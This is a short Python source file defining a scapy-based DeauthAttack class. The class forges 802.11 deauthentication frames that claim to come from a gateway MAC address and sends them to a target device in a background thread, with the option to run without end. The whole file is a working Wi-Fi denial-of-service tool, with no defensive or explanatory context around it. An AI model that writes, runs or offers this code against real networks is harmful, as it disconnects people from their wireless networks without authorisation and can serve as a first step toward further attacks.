from scapy.all import RadioTap, Dot11, Dot11Deauth, sendp
import time
import threading

class DeauthAttack:
    def __init__(self, interface="wlan0mon"):
        self.interface = interface
        self.running = False
        self.thread = None

    def start_attack(self, target_mac, gateway_mac, count=None):
        """
        Starts sending deauth packets.
        count: number of packets to send (None for infinite)
        """
        self.running = True
        self.thread = threading.Thread(target=self._attack, args=(target_mac, gateway_mac, count))
        self.thread.daemon = True
        self.thread.start()

    def _attack(self, target_mac, gateway_mac, count):
        # Frame construction:
        # addr1: destination (target)
        # addr2: source (gateway)
        # addr3: BSSID (gateway)
        dot11 = Dot11(addr1=target_mac, addr2=gateway_mac, addr3=gateway_mac)
        pkt = RadioTap()/dot11/Dot11Deauth(reason=7)

        sent = 0

        while self.running:
            try:
                sendp(pkt, iface=self.interface, count=10, inter=0.1, verbose=False)
                sent += 10
                if count and sent >= count:
                    break
            except Exception as e:
                print(f"Deauth error: {e}")
                break

    def stop_attack(self):
        self.running = False
        if self.thread:
            self.thread.join()
